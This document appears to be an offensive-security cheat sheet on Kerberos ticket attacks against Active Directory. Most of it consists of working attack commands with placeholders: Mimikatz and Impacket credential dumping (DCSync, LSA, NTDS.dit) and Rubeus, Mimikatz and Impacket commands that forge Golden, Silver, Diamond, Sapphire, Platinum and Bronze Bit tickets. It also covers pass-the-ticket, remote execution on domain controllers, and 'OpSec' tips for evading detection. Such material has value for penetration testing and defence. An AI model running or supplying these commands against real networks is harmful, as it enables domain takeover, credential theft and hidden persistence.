# Kerberos Ticket Attacks

Ticket forging and manipulation attacks abuse stolen Kerberos cryptographic keys (`krbtgt` RC4/AES keys or service account hashes) to mint or modify TGTs and TGSs offline or via KDC extensions. For core Kerberos flow and `.kirbi`/`.ccache` basics, see [Kerberos Authentication](kerberos.md).

---

## 1. Ticket Attack Comparison & Key Extraction

| Attack | Requires | Forges / Modifies | KDC Contact | Detectability |
|---|---|---|---|---|
| **Golden Ticket** | `krbtgt` NTLM/AES256 | Forged TGT offline | No (on creation) | Medium |
| **Silver Ticket** | Service NTLM/AES256 | Forged TGS offline | No | Low |
| **Diamond Ticket** | `krbtgt` AES256 (or RC4) | Real TGT + modified PAC | Yes | Very Low |
| **Sapphire Ticket** | `krbtgt` AES256 | Real TGT + stolen DA PAC (`S4U2Self` + `U2U`) | Yes | Very Low |
| **Platinum Ticket** | `krbtgt` AES256 | Recomputed Server + KDC PAC signatures | Yes | Very Low |
| **Bronze Bit (`CVE-2020-17049`)** | Service hash + KCD | Forged `forwardable` bit (`NOT_DELEGATED` bypass) | Yes | Low |

### Extract `krbtgt` & Service Account Keys

```cmd
:: DCSync krbtgt or a specific service/machine account (Mimikatz)
mimikatz.exe "lsadump::dcsync /domain:<DOMAIN> /user:krbtgt" exit
mimikatz.exe "lsadump::dcsync /domain:<DOMAIN> /user:<SERVICE_ACCOUNT>" exit
mimikatz.exe "lsadump::dcsync /domain:<DOMAIN> /user:<DC_NAME>$" exit

:: Local LSA/SAM on DC or target host
mimikatz.exe "privilege::debug" "lsadump::lsa /patch" exit
mimikatz.exe "token::elevate" "lsadump::sam" exit
```

```bash
# Impacket DCSync / offline NTDS.dit
impacket-secretsdump -just-dc-user krbtgt '<DOMAIN>/<USERNAME>:<PASSWORD>@<DC_IP>'
impacket-secretsdump -just-dc-user krbtgt -hashes ':<NT_HASH>' '<DOMAIN>/<USERNAME>@<DC_IP>'
impacket-secretsdump -ntds NTDS.dit -system SYSTEM LOCAL | grep krbtgt
```

---

## 2. Golden Ticket

Forges a TGT using the `krbtgt` key. Survives user password resets and account deletion; invalidated only by resetting the `krbtgt` password **twice** (waiting the TGT lifetime, default 10 hours, between resets).

```cmd
:: Mimikatz (prefer /aes256 and realistic /endin:600 /renewmax:10080 over default 10-year RC4)
mimikatz.exe "kerberos::golden /domain:<DOMAIN> /sid:<DOMAIN_SID> /aes256:<KRBTGT_AES256> /user:Administrator /id:500 /groups:512,513,518,519,520 /startoffset:0 /endin:600 /renewmax:10080 /ptt" exit
mimikatz.exe "kerberos::golden /domain:<DOMAIN> /sid:<DOMAIN_SID> /rc4:<KRBTGT_NT_HASH> /user:Administrator /ticket:golden.kirbi" exit
mimikatz.exe "kerberos::ptt golden.kirbi" exit
```

```powershell
# Rubeus (AES256, enterprise groups, or cross-domain /sids)
.\Rubeus.exe golden /aes256:<KRBTGT_AES256> /domain:<DOMAIN> /sid:<DOMAIN_SID> /user:Administrator /groups:512,513,519 /dc:<DC_FQDN> /endin:600 /renewmax:10080 /ptt
.\Rubeus.exe golden /rc4:<KRBTGT_NT_HASH> /domain:<DOMAIN> /sid:<DOMAIN_SID> /user:Administrator /ptt
```

```bash
# Impacket (Linux)
impacket-ticketer -nthash '<KRBTGT_NT_HASH>' -domain-sid '<DOMAIN_SID>' -domain '<DOMAIN>' -duration 7 -groups 512,518,519,520 Administrator
impacket-ticketer -aesKey '<KRBTGT_AES256>' -domain-sid '<DOMAIN_SID>' -domain '<DOMAIN>' Administrator
export KRB5CCNAME=Administrator.ccache
impacket-psexec -k -no-pass '<DOMAIN>/Administrator@<DC_FQDN>'
impacket-secretsdump -k -no-pass '<DC_FQDN>'
```

---

## 3. Silver Ticket

Forges a Service Ticket (TGS) directly with the target service or machine account's key—no KDC contact (`4768`/`4769` are not logged on the DC).

| SPN | Service | Access Gained | Account Key Needed |
|---|---|---|---|
| `cifs/<HOST>` | SMB File Share | `C$`, `ADMIN$` access | `<HOST>$` |
| `host/<HOST>` | Scheduled Tasks / WMI | Remote execution (`schtasks`) | `<HOST>$` |
| `http/<HOST>` | IIS Web Services | Web application access | `svc_iis` or `<HOST>$` |
| `MSSQLSvc/<HOST>` | SQL Server | Database access | `svc_sql` or `<HOST>$` |
| `wsman/<HOST>` | WinRM | PowerShell Remoting | `<HOST>$` |
| `ldap/<DC_FQDN>` | LDAP / Replication | AD queries & DCSync | `<DC_NAME>$` |
| `rpcss/<DC_FQDN>` | WMI / RPC | Remote WMI | `<DC_NAME>$` |

```cmd
:: Mimikatz CIFS / HOST / MSSQLSvc / LDAP Silver Tickets
mimikatz.exe "kerberos::golden /domain:<DOMAIN> /sid:<DOMAIN_SID> /rc4:<SERVICE_NT_HASH> /user:Administrator /service:cifs /target:<TARGET_FQDN> /ptt" exit
mimikatz.exe "kerberos::golden /domain:<DOMAIN> /sid:<DOMAIN_SID> /rc4:<MACHINE_NT_HASH> /user:Administrator /service:host /target:<TARGET_FQDN> /ptt" exit
mimikatz.exe "kerberos::golden /domain:<DOMAIN> /sid:<DOMAIN_SID> /rc4:<DC_MACHINE_NT_HASH> /user:Administrator /service:ldap /target:<DC_FQDN> /ptt" exit
```

```powershell
# Rubeus Silver Ticket
.\Rubeus.exe silver /service:cifs/<TARGET_FQDN> /aes256:<SERVICE_AES256> /sid:<DOMAIN_SID> /domain:<DOMAIN> /user:Administrator /ptt
```

```bash
# Impacket Silver Ticket
impacket-ticketer -nthash '<SERVICE_NT_HASH>' -domain-sid '<DOMAIN_SID>' -domain '<DOMAIN>' -spn 'cifs/<TARGET_FQDN>' Administrator
export KRB5CCNAME=Administrator.ccache
impacket-smbclient -k -no-pass '<TARGET_FQDN>'
```

---

## 4. Diamond, Sapphire, Platinum & Bronze Bit

### Diamond Ticket (Real TGT + Modified PAC)

Requests a genuine TGT from the KDC as a low-privilege user, decrypts it with the `krbtgt` key, modifies PAC groups, and re-encrypts—preserving legitimate KDC metadata and timestamps.

```powershell
.\Rubeus.exe diamond /enctype:aes256 /krbkey:<KRBTGT_AES256> /domain:<DOMAIN> /dc:<DC_FQDN> `
  /user:<USERNAME> /password:<PASSWORD> /ticketuser:Administrator /ticketuserid:500 /groups:512,519 /ptt
```

### Sapphire Ticket (Real TGT + Stolen DA PAC)

Uses `S4U2Self` + User-to-User (`U2U`) to extract a real Domain Admin's authentic PAC and inject it into a real TGT.

```powershell
.\Rubeus.exe sapphire /enctype:aes256 /krbkey:<KRBTGT_AES256> /domain:<DOMAIN> /dc:<DC_FQDN> `
  /user:<USERNAME> /password:<PASSWORD> /impersonateuser:Administrator /ptt
```

### Platinum Ticket (PAC Checksum Re-Signing)

Uses the `krbtgt` AES256 key together with `S4U2Self` and recomputes both PAC signatures (Server + KDC) so the KDC-issued ticket passes full PAC verification:

```bash
impacket-ticketer -aesKey '<KRBTGT_AES256>' -domain-sid '<DOMAIN_SID>' -domain '<DOMAIN>' \
  -extra-sid '<TARGET_DOMAIN_SID>-519' Administrator
```

### Bronze Bit (`CVE-2020-17049`)

Bypasses the `Account is sensitive and cannot be delegated` (`NOT_DELEGATED`) protection on unpatched DCs by forging the `forwardable` bit during Constrained Delegation (`S4U`):

```powershell
.\Rubeus.exe s4u /user:<SVC_ACCOUNT> /rc4:<SVC_NT_HASH> /impersonateuser:<SENSITIVE_ADMIN> `
  /domain:<DOMAIN> /dc:<DC_FQDN> /msdsspn:'cifs/<TARGET_FQDN>' /bronzebit /ptt
```

---

## 5. Pass-the-Ticket & Overpass-the-Hash

```cmd
:: Dump & triage tickets in LSASS
.\Rubeus.exe triage
.\Rubeus.exe dump /nowrap
mimikatz.exe "sekurlsa::tickets /export" exit

:: Create clean logon session & inject ticket (PtT)
.\Rubeus.exe createnetonly /program:cmd.exe /show
.\Rubeus.exe ptt /ticket:<BASE64_OR_KIRBI> /luid:<LUID>
mimikatz.exe "kerberos::ptt ticket.kirbi" exit
klist
.\Rubeus.exe purge
```

```cmd
:: Overpass-the-Hash (NTLM/AES -> TGT)
.\Rubeus.exe asktgt /user:<USERNAME> /aes256:<AES256_KEY> /domain:<DOMAIN> /ptt
mimikatz.exe "sekurlsa::pth /user:<USERNAME> /domain:<DOMAIN> /ntlm:<NT_HASH> /run:cmd.exe" exit
```

---

## 6. Detection, Evasion & Decision Tree

- **Key Event IDs:** `4768` (TGT request), `4769` (TGS request—flag `0x17` RC4 on AES domains or TGS without prior `4768`), `4771` (pre-auth failed), `4672` (admin logon), `4627` (group membership).
- **OpSec Best Practices:** Prefer `/aes256` over `/rc4`, match realistic domain lifetimes (`/endin:600`, `/renewmax:10080`), target real existing usernames/IDs, and prefer **Diamond/Sapphire** or **Silver** over raw offline **Golden** tickets.

```text
Have KRBTGT hash / AES256?
├─ YES -> Need stealth + AES256? -> Diamond / Sapphire Ticket (else Golden Ticket)
└─ NO  -> Have service account hash?
          ├─ YES -> Silver Ticket (CIFS/HOST/MSSQL/LDAP) or Bronze Bit (if KCD configured)
          └─ NO  -> Steal tickets from LSASS (PtT) or escalate first
```
